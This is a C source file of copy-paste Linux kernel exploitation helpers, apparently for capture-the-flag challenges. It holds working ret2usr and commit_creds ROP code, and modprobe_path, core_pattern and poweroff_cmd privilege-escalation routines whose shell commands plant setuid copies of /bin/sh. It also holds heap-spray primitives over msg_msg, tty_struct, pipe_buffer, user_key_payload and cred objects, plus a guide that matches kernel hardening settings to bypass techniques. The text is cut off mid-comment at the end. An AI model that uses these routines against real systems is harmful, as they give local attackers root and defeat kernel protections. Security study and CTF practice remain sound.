#include "libpwn.h"

/*
 * Copy/paste kernel-pwn helpers.
 *
 * References:
 *   https://ptr-yudai.hatenablog.com/entry/2020/03/16/165628
 *   https://r1ru.github.io/posts/3/
 *   https://github.com/mito753/Kernel-Exploit-Dojo
 *
 * The kernel structs below are partial exploit views for x86-64, not stable
 * userspace ABIs. Check the target kernel's vmlinux/BTF before using offsets.
 */

typedef void (*kwrite_fn)(size_t dst, const void *src, size_t len);
typedef void (*trigger_fn)(void);

/* ========================================================================== */
/* Kernel configuration -> technique decision guide                            */
/* ========================================================================== */
/*
 * Read the target config inside the QEMU VM before choosing a technique:
 *   zcat /proc/config.gz | grep CONFIG_X          (IKCONFIG_PROC)
 *   cat /boot/config-$(uname -r) | grep CONFIG_X  (IKCONFIG)
 *   cat /proc/sys/kernel/unprivileged_bpf_disabled
 *   cat /proc/sys/vm/unprivileged_userfaultfd
 *   cat /sys/kernel/slab/<cache>/order
 * Check these with gdb/gef or by reading the config files directly.
 *
 * CONFIG_RANDOMIZE_BASE (KASLR)
 *   ON : leak kbase first (seq_operations / tty_struct / msg_msg /
 *        timerfd_ctx / pipe_buffer->ops). Use the object sections below.
 *   OFF: kernel_base = 0xffffffff81000000; fixed offsets work.
 *
 * CONFIG_FUNCTION_ALIGNMENT / CONFIG_FG_KASLR (function-granular KASLR)
 *   ON : fixed gadget/function offsets break -> resolve via __ksymtab.
 *   OFF: commit_creds/prepare_kernel_cred at kbase + fixed offset.
 *
 * CONFIG_PAGE_TABLE_ISOLATION (KPTI)
 *   ON : return through the KPTI trampoline (+22) -> iret frame.
 *   OFF: plain `swapgs; iretq` frame works.
 *
 * CONFIG_SMEP / CONFIG_SMAP
 *   ON : no ret2usr; use kernel ROP / ret2pt_regs.
 *   OFF: ret2usr / ring0 user shellcode works.
 *
 * CONFIG_SLAB_FREELIST_HARDENED
 *   ON : freelist pointers encoded -> slub_encode_ptr/decode with `random`.
 *   OFF: write the raw next pointer.
 *
 * CONFIG_SLAB_FREELIST_RANDOM
 *   ON : new-slab freelist order randomized -> fill/groom slabs and leak the
 *        target object address before poisoning.
 *   OFF: deterministic LIFO freelist.
 *
 * CONFIG_INIT_ON_ALLOC_DEFAULT_ON / CONFIG_INIT_ON_FREE_DEFAULT_ON
 *   ON : chunks are zeroed on (re)alloc -> sprays must write every byte and
 *        cannot rely on stale headers; adjust msg_msg/user_key sizes.
 *   OFF: stale-content leaks are possible.
 *
 * CONFIG_STATIC_USERMODEHELPER
 *   ON : modprobe_path / core_pattern are ignored -> use cred overwrite,
 *        kernel ROP, or page-cache/Dirty Pipe instead.
 *   OFF: modprobe_path / core_pattern techniques work.
 *
 * CONFIG_CHECKPOINT_RESTORE
 *   ON : msgrcv(MSG_COPY) works -> non-destructive peek_msg_msg().
 *   OFF: only consuming msgrcv; re-send messages when needed.
 *
 * CONFIG_KEYS
 *   ON : add_key/user_key_payload spray available.
 *   OFF: use msg_msg / pipe_buffer / sk_buff sprays instead.
 *
 * CONFIG_USERFAULTFD (+ vm.unprivileged_userfaultfd)
 *   ON : register_userfaultfd() race template works.
 *   OFF: use the FUSE page-fault blocking template or a slow-path race.
 *
 * CONFIG_BPF_SYSCALL (+ kernel.unprivileged_bpf_disabled)
 *   ON : eBPF verifier / ret2eBPF paths available.
 *   OFF: no BPF reachability -> pick another primitive.
 *
 * CONFIG_IO_URING
 *   ON : io_uring sprays / restricted-I/O bypass available.
 *   OFF: skip io_uring sections.
 *
 * CONFIG_SLUB vs CONFIG_SLAB
 *   SLUB (default): per-CPU freelist; slab order from
 *                   /sys/kernel/slab/<cache>/order.
 *   SLAB (old):     different metadata; freelist poisoning helpers differ.
 *
 * CONFIG_KFENCE
 *   ON : sampled allocations land on guarded pages with a FIFO freelist;
 *        detect the ~100 ms gate and target the pool (Fence2Pwn) or avoid
 *        sampled call sites. See the KFENCE section below.
 *   OFF: normal SLUB behavior.
 *
 * CONFIG_DEBUG_INFO_BTF
 *   ON : confirm struct offsets (bpftool btf dump file vmlinux).
 *   OFF: verify offsets against the matching vmlinux/headers.
 */

/* ========================================================================== */
/* Dump buffer: use libpwn.h dump_hex()                                        */
/* ========================================================================== */

/* dump_hex() already exists in libpwn.h; do not re-implement it.
 *   dump_hex(leak, 0x40);   // 8-byte words: [000] 0xffffffff81...
 * Use it on seq_operations (0x20), tty_struct->ops, pipe_buffer[], etc.
 *
 * Example — inspecting a corrupted msg_msg / leaked object:
 *   unsigned char leak[0x400] = {0};     // declare the output buffer
 *   read_msg_msg(qid, 1, leak, 0x400);   // over-read after m_ts corruption
 *   dump_hex(leak, 0x40);                // spot 0xffffffff8.. / 0xffff8880..
 *
 *   unsigned char keybuf[0x400] = {0};
 *   long n = read_user_key_payload(serial, keybuf, sizeof(keybuf));
 *   dump_hex(keybuf, (size_t)n);         // qword view of the key payload
 */

/* ========================================================================== */
/* Save userland state                                                         */
/* ========================================================================== */

#include <unistd.h>

size_t user_cs, user_ss, user_sp, user_rflags;

static void get_shell(void)
{
    log_info("uid=%u euid=%u", (unsigned)getuid(), (unsigned)geteuid());
    execl("/bin/sh", "sh", "-p", NULL);
    die("execl");
}

static void save_state(void)
{
    asm volatile(
        "mov %%cs, %0;"
        "mov %%ss, %1;"
        "mov %%rsp, %2;"
        "pushfq;"
        "pop %3;"
        : "=r"(user_cs), "=r"(user_ss), "=r"(user_sp),
          "=r"(user_rflags)
        :
        : "memory"
    );
}

/* ========================================================================== */
/* ret2usr                                                                     */
/* ========================================================================== */

static void ret2usr(size_t prepare_kernel_cred, size_t commit_creds)
{
    void *(*prepare_cred)(void *) =
        (void *(*)(void *))prepare_kernel_cred;
    int (*commit)(void *) = (int (*)(void *))commit_creds;

    commit(prepare_cred(NULL));

    asm volatile(
        "pushq %[ss];"
        "pushq %[sp];"
        "pushq %[rflags];"
        "pushq %[cs];"
        "pushq %[rip];"
        "swapgs;"
        "iretq;"
        :
        : [ss] "r"(user_ss), [sp] "r"(user_sp),
          [rflags] "r"(user_rflags), [cs] "r"(user_cs),
          [rip] "r"((size_t)get_shell)
        : "memory"
    );

    __builtin_unreachable();
}

/* ========================================================================== */
/* Kernel ROP                                                                  */
/* ========================================================================== */

static size_t *build_commit_creds_rop(size_t kbase)
{
    static size_t rop[32];
    size_t i = 0;

    /* Replace every placeholder with a target-kernel address. */
    size_t pop_rdi = KADDR(0xffffffff81000000UL, kbase);
    size_t mov_rdi_rax = KADDR(0xffffffff81000000UL, kbase);
    size_t prepare_kernel_cred = KADDR(0xffffffff81000000UL, kbase);
    size_t commit_creds = KADDR(0xffffffff81000000UL, kbase);
    size_t kpti_trampoline = KADDR(0xffffffff81000000UL, kbase);

    memset(rop, 0, sizeof(rop));
    rop[i++] = pop_rdi;
    rop[i++] = 0;
    rop[i++] = prepare_kernel_cred;
    rop[i++] = mov_rdi_rax;
    rop[i++] = commit_creds;
    rop[i++] = kpti_trampoline + 22;
    rop[i++] = 0;
    rop[i++] = 0;
    rop[i++] = (size_t)get_shell;
    rop[i++] = user_cs;
    rop[i++] = user_rflags;
    rop[i++] = user_sp;
    rop[i++] = user_ss;

    return rop;
}

/* ========================================================================== */
/* modprobe_path                                                               */
/* ========================================================================== */

#define MODPROBE_SCRIPT  "/tmp/x"
#define MODPROBE_TRIGGER "/tmp/y"
#define MODPROBE_SHELL   "/tmp/sh"

static void modprobe_attack(kwrite_fn kwrite, size_t modprobe_path)
{
    system("echo '#!/bin/sh\ncp /bin/sh /tmp/sh\nchmod 4755 /tmp/sh' > /tmp/x");
    system("chmod +x /tmp/x");
    system("printf '\\xff\\xff\\xff\\xff' > /tmp/y; chmod +x /tmp/y");

    kwrite(modprobe_path, MODPROBE_SCRIPT, sizeof(MODPROBE_SCRIPT));
    system(MODPROBE_TRIGGER);
    system(MODPROBE_SHELL " -p");
}

/* Example: modprobe_attack(kernel_write, modprobe_path); */

/* ========================================================================== */
/* core_pattern                                                                */
/* ========================================================================== */

#include <signal.h>
#include <sys/wait.h>

#define CORE_SCRIPT  "/tmp/core"
#define CORE_PAYLOAD "|/tmp/core"
#define CORE_SHELL   "/tmp/core_sh"

static void core_pattern_attack(kwrite_fn kwrite, size_t core_pattern)
{
    system("echo '#!/bin/sh\ncp /bin/sh /tmp/core_sh\nchmod 4755 /tmp/core_sh' > /tmp/core");
    system("chmod +x /tmp/core");

    kwrite(core_pattern, CORE_PAYLOAD, sizeof(CORE_PAYLOAD));

    if (fork() == 0) {
        signal(SIGSEGV, SIG_DFL);
        raise(SIGSEGV);
        _exit(1);
    }
    wait(NULL);
    system(CORE_SHELL " -p");
}

/* Example: core_pattern_attack(kernel_write, core_pattern); */

/* ========================================================================== */
/* poweroff_cmd                                                                */
/* ========================================================================== */

#define POWEROFF_SCRIPT "/tmp/poweroff"
#define POWEROFF_SHELL  "/tmp/poweroff_sh"

static void poweroff_cmd_attack(kwrite_fn kwrite, size_t poweroff_cmd,
                                trigger_fn trigger_orderly_poweroff)
{
    system("echo '#!/bin/sh\ncp /bin/sh /tmp/poweroff_sh\nchmod 4755 /tmp/poweroff_sh' > /tmp/poweroff");
    system("chmod +x /tmp/poweroff");

    kwrite(poweroff_cmd, POWEROFF_SCRIPT, sizeof(POWEROFF_SCRIPT));
    trigger_orderly_poweroff();
    system(POWEROFF_SHELL " -p");
}

/* Example: poweroff_cmd_attack(kernel_write, poweroff_cmd, trigger); */

/* ========================================================================== */
/* shm_file_data: shmat() -> kmalloc-32 (historical kernels)                   */
/* ========================================================================== */

#include <sys/shm.h>

struct shm_file_data_view {
    void *ns;
    void *vm_ops;
    void *file;
    void *mlock_user;
};

struct shm_file_data_handle {
    int shmid;
    void *mapping;
};

static struct shm_file_data_handle kmalloc_shm_file_data(void)
{ // shmget() + shmat()
    struct shm_file_data_handle h;

    h.shmid = shmget(IPC_PRIVATE, 0x1000, IPC_CREAT | 0600);
    if (h.shmid < 0)
        die("shmget");

    h.mapping = shmat(h.shmid, NULL, 0);
    if (h.mapping == (void *)-1)
        die("shmat");

    return h;
}

static void free_shm_file_data(struct shm_file_data_handle *h)
{ // shmdt() + shmctl(IPC_RMID)
    shmdt(h->mapping);
    shmctl(h->shmid, IPC_RMID, NULL);
}

/* Example:
 * struct shm_file_data_handle shm = kmalloc_shm_file_data(); // kmalloc-32
 * free_shm_file_data(&shm);
 */

/* ========================================================================== */
/* seq_operations: open() -> kmalloc-32                                        */
/* Ref: 2025/TsukuCTF_2025/Pwn_easy_kernel (seq_operations->start overwrite)   */
/* ========================================================================== */

#include <fcntl.h>

struct seq_operations_view {
    size_t start;
    size_t stop;
    size_t next;
    size_t show;
};

static int kmalloc_seq_operations(const char *path)
{ // open()
    int fd = open(path, O_RDONLY);
    if (fd < 0)
        die("open seq_file");
    return fd;
}

static void read_seq_operations(int fd)
{ // read()
    char byte;
    lseek(fd, 0, SEEK_SET);
    (void)read(fd, &byte, 1); /* Calls seq_operations callbacks. */
}

static void free_seq_operations(int fd)
{ // close()
    close(fd);
}

/* Example:
 * int seq = kmalloc_seq_operations("/proc/self/stat"); // kmalloc-32
 * read_seq_operations(seq);                           // trigger callbacks
 * free_seq_operations(seq);                         // free object
 */

/* ========================================================================== */
/* msg_msg: msgsnd() -> chosen kmalloc cache                                   */
/* Ref: 2024/BackdoorCTF_2024/Pwn_Kuwu, 2021/ASIS_CTF_Quals_2021/Pwn_Mini_memo */
/* ========================================================================== */

#include <sys/msg.h>

#define MSG_MSG_HEADER_SIZE 0x30
#define MSG_TEXT_MAX        0x2000      /* /proc/sys/kernel/msgmax */

struct msg_msg_view {
    size_t next;
    size_t prev;
    long m_type;
    size_t m_ts;
    size_t next_seg;
    size_t security;
};

struct user_msg {
    long mtype;
    unsigned char mtext[];
};

static int make_msg_queue(void)
{ // msgget()
    int qid = msgget(IPC_PRIVATE, 0600 | IPC_CREAT);
    if (qid < 0)
        die("msgget");
    return qid;
}

/* alloc_size is the msg_msg header (0x30) + requested mtext:
 *   text <= 0xfd0 -> one primary object (kmalloc-64 .. kmalloc-4096)
 *   text >  0xfd0 -> kernel chains msg_msgseg objects automatically
 *                    (each segment payload up to 0x1000)
 * max text = /proc/sys/kernel/msgmax (default 0x2000).
 * Examples: 0x400 -> kmalloc-1024, 0x1000 -> kmalloc-4096,
 *           0x2000 -> primary 0x1000 + msg_msgseg chain.
 */
static void kmalloc_msg_msg(int qid, size_t alloc_size, long type,
                            unsigned char fill)
{ // msgsnd()
    if (alloc_size <= MSG_MSG_HEADER_SIZE) {
        log_error("msg_msg alloc_size must be > 0x30");
        exit(EXIT_FAILURE);
    }

    size_t text_size = alloc_size - MSG_MSG_HEADER_SIZE;
    if (text_size > MSG_TEXT_MAX) {
        log_error("msg text exceeds msgmax 0x%x", MSG_TEXT_MAX);
        exit(EXIT_FAILURE);
    }

    struct user_msg *msg = malloc(sizeof(long) + text_size);
    if (!msg)
        die("malloc msg");

    msg->mtype = type;
    memset(msg->mtext, fill, text_size);
    if (msgsnd(qid, msg, text_size, 0) < 0)
        die("msgsnd");
    free(msg);
}

/* Receive one message. Without MSG_COPY, msgrcv consumes that message. */
static ssize_t read_msg_msg(int qid, long type, void *out,
                            size_t out_size)
{ // msgrcv()
    struct user_msg *msg = malloc(sizeof(long) + out_size);
    if (!msg)
        die("malloc msg");

    ssize_t n = msgrcv(qid, msg, out_size, type, MSG_NOERROR);
    if (n < 0)
        die("msgrcv");

    memcpy(out, msg->mtext, (size_t)n);
    free(msg);
    return n;
}

static void free_msg_queue(int qid)
{ // msgctl(IPC_RMID)
    if (msgctl(qid, IPC_RMID, NULL) < 0)
        die("msgctl IPC_RMID");
}

/* Example:
 *   unsigned char leak[0x400] = {0};      // declare the output buffer
 *   int qid = make_msg_queue();
 *
 *   // Primary object only: 0x400 total -> kmalloc-1024.
 *   kmalloc_msg_msg(qid, 0x400, 1, 'A');
 *   read_msg_msg(qid, 1, leak, sizeof(leak)); // msgrcv(): reads + consumes
 *
 *   // Segmented: text > 0xfd0 -> primary + msg_msgseg chain (same function).
 *   kmalloc_msg_msg(qid, 0x2000, 2, 'B');     // primary 0x1000 + segments
 *
 *   free_msg_queue(qid);
 */

/* ========================================================================== */
/* subprocess_info: socket() -> transient kmalloc-128 (historical kernels)     */
/* Ref: https://ptr-yudai.hatenablog.com/entry/2020/03/16/165628              */
/* ========================================================================== */

#include <sys/socket.h>

struct subprocess_info_view {
    size_t work_next;
    size_t work_prev;
    size_t work_func;
    size_t complete;
    size_t path;
    size_t argv;
    size_t envp;
    size_t cleanup;
};

/* This unsupported-family request may invoke request_module(). The
 * subprocess_info object is temporary and is freed by the kernel automatically.
 */
static void trigger_subprocess_info(void)
{ // socket() -> request_module()
    int fd = socket(22, AF_INET, 0);
    if (fd >= 0)
        close(fd);
}

/* Example: trigger_subprocess_info(); // transient kmalloc-128 */

/* ========================================================================== */
/* cred spray: fork() -> cred object (DirtyCred / cross-cache target)          */
/* Ref: https://r1ru.github.io/posts/3/ (DirtyCred), 2022/corCTF_2022/Pwn_Cache_of_Castaways */
/* ========================================================================== */

struct cred_view {
    unsigned int usage;
    unsigned int uid, gid, suid, sgid;
    unsigned int euid, egid, fsuid, fsgid;
    /* Remaining layout is kernel-version/config dependent. */
};

struct cred_handle {
    pid_t pid;
    int release_fd;
};

static struct cred_handle alloc_cred_process(void)
{ // fork()
    int sync_pipe[2];
    struct cred_handle h;

    if (pipe(sync_pipe) < 0)
        die("pipe");

    h.pid = fork();
    if (h.pid < 0)
        die("fork");

    if (h.pid == 0) {
        char byte;
        close(sync_pipe[1]);
        (void)read(sync_pipe[0], &byte, 1); /* Keep child and cred alive. */
        _exit(0);
    }

    close(sync_pipe[0]);
    h.release_fd = sync_pipe[1];
    return h;
}

static void free_cred_process(struct cred_handle *h)
{ // close() + waitpid()
    close(h->release_fd);
    waitpid(h->pid, NULL, 0);
}

/* Example:
 * struct cred_handle cred = alloc_cred_process();
 * free_cred_process(&cred);
 * This sprays/releases a process credential; it does not read or create a UAF.
 * Modern kernels commonly use a dedicated cred_jar slab, not kmalloc-192.
 */

/* ========================================================================== */
/* struct file: shmget() -> file allocation (cache is version-dependent)       */
/* ========================================================================== */

struct file_view {
    size_t f_list_next;
    size_t f_list_prev;
    size_t f_path_mnt;
    size_t f_path_dentry;
    size_t f_inode;
    size_t f_op;
};

static int kmalloc_file(void)
{ // shmget()
    int shmid = shmget(IPC_PRIVATE, 0x1000, IPC_CREAT | 0600);
    if (shmid < 0)
        die("shmget file");
    return shmid;
}

static void free_file(int shmid)
{ // shmctl(IPC_RMID)
    if (shmctl(shmid, IPC_RMID, NULL) < 0)
        die("shmctl file");
}

/* Example:
 * int file = kmalloc_file(); // kmalloc-256 in the referenced older kernel
 * free_file(file);          // often a dedicated filp cache on modern kernels
 */

/* ========================================================================== */
/* timerfd_ctx: timerfd_create() -> kmalloc-256 (target-dependent)             */
/* Ref: 2024/CrewCTF_2024/Pwn_KUlele (timerfd_ctx leak + freelist hardening)   */
/* ========================================================================== */

#include <sys/timerfd.h>

struct timerfd_ctx_view {
    size_t might_cancel_list_next;
    size_t might_cancel_list_prev;
    size_t clockid;
    size_t ticks;
    size_t expired;
    size_t tmr_function; /* Commonly useful kernel-text leak. */
    size_t tmr_base;     /* Commonly useful kernel-heap leak. */
};

static int kmalloc_timerfd_ctx(void)
{ // timerfd_create()
    int fd = timerfd_create(CLOCK_REALTIME, 0);
    if (fd < 0)
        die("timerfd_create");
    return fd;
}

static void free_timerfd_ctx(int fd)
{ // close()
    close(fd);
}

/* Example:
 * int tfd = kmalloc_timerfd_ctx(); // commonly kmalloc-256
 * free_timerfd_ctx(tfd);
 */

/* ========================================================================== */
/* tty_struct: open(/dev/ptmx) -> kmalloc-1024                                 */
/* Ref: 2025/UIUCTF_2025/Pwn_Baby_Kernel (tty_struct ops hijack)              */
/* ========================================================================== */

#include <sys/ioctl.h>

struct tty_struct_view {
    unsigned int magic;
    unsigned int kref;
    size_t dev;
    size_t driver;
    size_t ops; /* tty_operations: kernel leak and RIP-control target. */
};

static int kmalloc_tty_struct(void)
{ // open("/dev/ptmx")
    int fd = open("/dev/ptmx", O_RDWR | O_NOCTTY);
    if (fd < 0)
        die("open /dev/ptmx");
    return fd;
}

static int call_tty_struct_ioctl(int fd, unsigned long request,
                                 unsigned long arg)
{ // ioctl()
    return ioctl(fd, request, arg); /* Calls tty_struct->ops->ioctl. */
}

static void free_tty_struct(int fd)
{ // close()
    close(fd);
}

/* Example:
 * int ptmx = kmalloc_tty_struct();                    // kmalloc-1024
 * call_tty_struct_ioctl(ptmx, request, argument);     // trigger ops->ioctl
 * free_tty_struct(ptmx);
 */

/* ========================================================================== */
/* pipe_buffer array: pipe() -> commonly kmalloc-1024                          */
/* Ref: 2026/b01lers_CTF_2026/Pwn_throughthewall, 2025/Codegate_CTF_2025_Preliminary/Pwn_pew */
/* ========================================================================== */

struct pipe_buffer_view {
    size_t page;
    unsigned int offset;
    unsigned int len;
    size_t ops;
    unsigned int flags;
    unsigned int pad;
    size_t private;
};

struct pipe_buffer_handle {
    int read_fd;
    int write_fd;
};

static struct pipe_buffer_handle kmalloc_pipe_buffer(void)
{ // pipe()
    int fds[2];
    if (pipe(fds) < 0)
        die("pipe");

    return (struct pipe_buffer_handle){
        .read_fd = fds[0],
        .write_fd = fds[1],
    };
}

static void write_pipe_data(struct pipe_buffer_handle *p,
                            const void *data, size_t size)
{ // write()
    if (write(p->write_fd, data, size) != (ssize_t)size)
        die("write pipe");
}

static ssize_t read_pipe_data(struct pipe_buffer_handle *p,
                              void *data, size_t size)
{ // read()
    return read(p->read_fd, data, size);
}

static void free_pipe_buffer(struct pipe_buffer_handle *p)
{ // close()
    close(p->read_fd);
    close(p->write_fd);
}

/* Example:
 * struct pipe_buffer_handle p = kmalloc_pipe_buffer(); // often kmalloc-1024
 * write_pipe_data(&p, "A", 1);                        // populate buffer/page
 * read_pipe_data(&p, out, 1);
 * free_pipe_buffer(&p);
 */

/* ========================================================================== */
/* setxattr value: temporary controlled kmalloc(size), then automatic kfree    */
/* Ref: 2022/N1CTF_2022/Pwn_Praymoon (setxattr + userfaultfd reclaim)         */
/* ========================================================================== */

#include <sys/xattr.h>

/* The kernel copies value into a temporary buffer of controlled size.
 * It is normally freed before setxattr() returns; userfaultfd is commonly used
 * when an exploit needs to pause while that allocation is live.
 */
static void spray_setxattr_once(const char *path, size_t alloc_size,
                                 unsigned char fill)
{ // setxattr()
    void *value = malloc(alloc_size);
    if (!value)
        die("malloc xattr");

    memset(value, fill, alloc_size);
    if (setxattr(path, "user.x", value, alloc_size, 0) < 0)
        die("setxattr");
    free(value);
}

/* Example:
 * spray_setxattr_once("/tmp/file", 0x200, 'A'); // temporary kmalloc-512
 */

/* ========================================================================== */
/* sk_buff data: socket send -> queued controlled allocation                   */
/* Ref: 2026/tkbctf5/Pwn_Hungry_Goats (sk_buff data_len -> page UAF)          */
/* ========================================================================== */

#include <sys/socket.h>

struct sk_buff_spray {
    int tx;
    int rx;
};

static struct sk_buff_spray spray_sk_buff(size_t data_size,
                                           unsigned char fill)
{ // socketpair() + send()
    int sv[2];
    void *data = malloc(data_size);
    if (!data)
        die("malloc skb data");

    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) < 0)
        die("socketpair");

    memset(data, fill, data_size);
    if (send(sv[0], data, data_size, 0) != (ssize_t)data_size)
        die("send skb");

    free(data);
    return (struct sk_buff_spray){.tx = sv[0], .rx = sv[1]};
}

/* Receive one datagram. recv() consumes that queued skb; it creates no UAF. */
static ssize_t read_sk_buff(struct sk_buff_spray *s, void *out,
                            size_t out_size)
{ // recv()
    return recv(s->rx, out, out_size, 0);
}

static void close_sk_buff_spray(struct sk_buff_spray *s)
{ // close()
    close(s->tx);
    close(s->rx);
}

/* Example:
 * struct sk_buff_spray skb = spray_sk_buff(0x200, 'A');
 * read_sk_buff(&skb, out, sizeof(out)); // recv(): reads + consumes one skb
 * close_sk_buff_spray(&skb);
 * Cache selection includes skb overhead and varies by kernel/configuration.
 */

/* ========================================================================== */
/* sendmsg control: temporary controlled kmalloc(control_size)                 */
/* Ref: https://ptr-yudai.hatenablog.com/entry/2020/03/16/165628              */
/* ========================================================================== */

#include <sys/socket.h>

/*
 * sendmsg() copies msg_control into a temporary kernel buffer. The allocation
 * is freed before sendmsg() returns. A malformed control message may make the
 * syscall fail after the temporary allocation has served its spray purpose.
 */
static void spray_sendmsg_control_once(size_t alloc_size,
                                        unsigned char fill)
{ // sendmsg()
    int sv[2];
    char byte = 'A';
    struct iovec iov = {
        .iov_base = &byte,
        .iov_len = sizeof(byte),
    };
    void *control = malloc(alloc_size);
    if (!control)
        die("malloc sendmsg control");

    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) < 0)
        die("socketpair sendmsg");

    memset(control, fill, alloc_size);
    struct msghdr msg = {
        .msg_iov = &iov,
        .msg_iovlen = 1,
        .msg_control = control,
        .msg_controllen = alloc_size,
    };

    (void)sendmsg(sv[0], &msg, 0);
    close(sv[0]);
    close(sv[1]);
    free(control);
}

/* Example:
 * spray_sendmsg_control_once(0x200, 'A'); // temporary kmalloc-512
 */

/* ========================================================================== */
/* CPU pinning                                                                 */
/* ========================================================================== */

#include <sched.h>

static void pin_cpu(int cpu)
{ // sched_setaffinity()
    cpu_set_t set;

    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof(set), &set) < 0)
        die("sched_setaffinity");
}

/* ========================================================================== */
/* user_key_payload: add_key() -> controlled kmalloc spray                     */
/* ========================================================================== */

#include <sys/syscall.h>

#define KEY_SPEC_PROCESS_KEYRING -2
#define KEYCTL_UPDATE             2
#define KEYCTL_REVOKE             3
#define KEYCTL_READ               11

struct user_key_payload_view {
    size_t rcu_next;      /* struct rcu_head.next */
    size_t rcu_func;      /* struct rcu_head.func */
    unsigned short datalen;
    /* char data[] follows at 0x18 on x86-64 */
};

/* allocation = 0x18-byte header + payload_size. Verify header on target:
 *   payload 0x08  -> kmalloc-32
 *   payload 0x28  -> kmalloc-64
 *   payload 0xe8  -> kmalloc-256
 *   payload 0x3e8 -> kmalloc-1024
 * Subject to /proc/sys/kernel/keys/{maxbytes,maxkeys}. */
static int32_t kmalloc_user_key_payload(const char *desc, size_t payload_size,
                                        unsigned char fill)
{ // add_key()
    void *payload = malloc(payload_size);
    if (!payload)
        die("malloc key payload");

    memset(payload, fill, payload_size);
    int32_t serial = syscall(SYS_add_key, "user", desc, payload,
                             payload_size, KEY_SPEC_PROCESS_KEYRING);
    free(payload);
    if (serial < 0)
        die("add_key");
    return serial;
}

static long read_user_key_payload(int32_t serial, void *out, size_t size)
{ // keyctl(KEYCTL_READ)
    return syscall(SYS_keyctl, KEYCTL_READ, serial, out, size, 0);
}

static void update_user_key_payload(int32_t serial, const void *in, size_t size)
{ // keyctl(KEYCTL_UPDATE)
    if (syscall(SYS_keyctl, KEYCTL_UPDATE, serial, in, size, 0) < 0)
        die("keyctl update");
}

static void free_user_key_payload(int32_t serial)
{ // keyctl(KEYCTL_REVOKE)
    syscall(SYS_keyctl, KEYCTL_REVOKE, serial, 0, 0, 0);
}

/* Example — heap spray then OOB read (Praymoon-style):
 *
 *   int32_t keys[0x100] = {0};             // key serials
 *   unsigned char leak[0x400] = {0};       // declare the output buffer
 *
 *   // 1. Spray many key payloads of the target size.
 *   for (int i = 0; i < 0x100; i++)
 *       keys[i] = kmalloc_user_key_payload("k", 0x3e8, 'A'); // kmalloc-1024
 *
 *   // 2. Revoke the victim so its slab slot is freed.
 *   free_user_key_payload(keys[VICTIM]);
 *
 *   // 3. Trigger the vuln to reclaim that slot with a victim object.
 *
 *   // 4. Leak through the still-valid key read primitive.
 *   long n = read_user_key_payload(keys[VICTIM], leak, sizeof(leak));
 *
 * Ref: Kernel-Exploit-Dojo
 *   - 2022/N1CTF_2022/Pwn_Praymoon   (user_key_payload OOB read)
 *   - 2021/VULNCON_CTF_2021/Pwn_IPS  (add_key size expansion + freelist hijack)
 */

/* ========================================================================== */
/* msg_msg: non-destructive peek (MSG_COPY)                                    */
/* ========================================================================== */

#define MSG_COPY        040000      /* copy without consuming */
#define IPC_NOWAIT      04000
#define DATALEN_MSG     0xfd0       /* PAGE_SIZE - sizeof(msg_msg) */
#define DATALEN_SEG     0xff8       /* PAGE_SIZE - sizeof(msg_msgseg) */

struct msg_msgseg_view {
    size_t next;
    /* char data[] follows */
};

/* Peek a message by queue index WITHOUT removing it (non-destructive read). */
static ssize_t peek_msg_msg(int qid, size_t index, void *out, size_t out_size)
{ // msgrcv(MSG_COPY | IPC_NOWAIT)
    struct user_msg *msg = malloc(sizeof(long) + out_size);
    if (!msg)
        die("malloc msg");

    ssize_t n = msgrcv(qid, msg, out_size, (long)index,
                       MSG_COPY | IPC_NOWAIT | MSG_NOERROR);
    if (n < 0)
        die("msgrcv MSG_COPY");

    memcpy(out, msg->mtext, (size_t)n);
    free(msg);
    return n;
}

/* Example — segmented spray + non-destructive peek:
 *
 *   unsigned char big_leak[0x2000] = {0};  // declare the output buffer
 *   int qid = make_msg_queue();
 *
 *   // text > 0xfd0 -> kmalloc_msg_msg builds primary + msg_msgseg chain.
 *   kmalloc_msg_msg(qid, 0x2000, 1, 'B');
 *
 *   // Corrupt m_ts with a heap overflow, then over-read adjacent objects:
 *   read_msg_msg(qid, 1, big_leak, sizeof(big_leak));  // consuming
 *
 *   // Or read WITHOUT removing the message (non-destructive):
 *   peek_msg_msg(qid, 0, big_leak, sizeof(big_leak));  // MSG_COPY
 *
 * Ref: Kernel-Exploit-Dojo
 *   - 2021/pbctf_2021/Pwn_Nightclub     (msg_msg m_ts corruption -> leak)
 *   - 2024/BackdoorCTF_2024/Pwn_Kuwu    (msg_msg overlap + pipe_buffer)
 *   - MSG_COPY needs CONFIG_CHECKPOINT_RESTORE
 */

/* ========================================================================== */
/* pipe ring spray: many pipes + ring resize                                   */
/* ========================================================================== */

#include <fcntl.h>

struct pipe_spray {
    int (*fds)[2];
    size_t count;
};

/* pipe_buffer[] = ring_capacity * sizeof(struct pipe_buffer).
 * sizeof(struct pipe_buffer) == 0x28 on x86-64:
 *   default 16 buffers -> 0x280 -> kmalloc-1024
 *   F_SETPIPE_SZ(0x1000*8)  -> 128 buffers -> 0x1400 -> kmalloc-8192
 * pipe_size is bytes, rounded to page/power-of-two, bounded by
 * /proc/sys/fs/pipe-max-size. */
static struct pipe_spray *spray_pipe_buffers(size_t count, size_t pipe_size)
{ // pipe() + fcntl(F_SETPIPE_SZ)
    struct pipe_spray *p = calloc(1, sizeof(*p));
    if (!p)
        die("calloc pipe spray");

    p->fds = calloc(count, sizeof(*p->fds));
    p->count = count;
    for (size_t i = 0; i < count; i++) {
        if (pipe(p->fds[i]) < 0)
            die("pipe");
        if (pipe_size && fcntl(p->fds[i][1], F_SETPIPE_SZ, pipe_size) < 0)
            die("fcntl F_SETPIPE_SZ");
    }
    return p;
}

static void fill_pipe_ring(struct pipe_spray *p, size_t index, size_t bytes)
{ // write()
    char byte = 'A';
    while (bytes--) {
        if (write(p->fds[index][1], &byte, 1) != 1)
            die("write pipe");
    }
}

static void drain_pipe_ring(struct pipe_spray *p, size_t index, size_t bytes)
{ // read()
    char byte;
    while (bytes--) {
        if (read(p->fds[index][0], &byte, 1) != 1)
            die("read pipe");
    }
}

static void free_pipe_spray(struct pipe_spray *p)
{ // close()
    for (size_t i = 0; i < p->count; i++) {
        close(p->fds[i][0]);
        close(p->fds[i][1]);
    }
    free(p->fds);
    free(p);
}

/* Example — pipe_buffer reclaim (throughthewall / pew):
 *
 *   // 1. Fill heap with many pipe_buffer arrays of the victim cache.
 *   struct pipe_spray *pipes = spray_pipe_buffers(0x100, 0);
 *
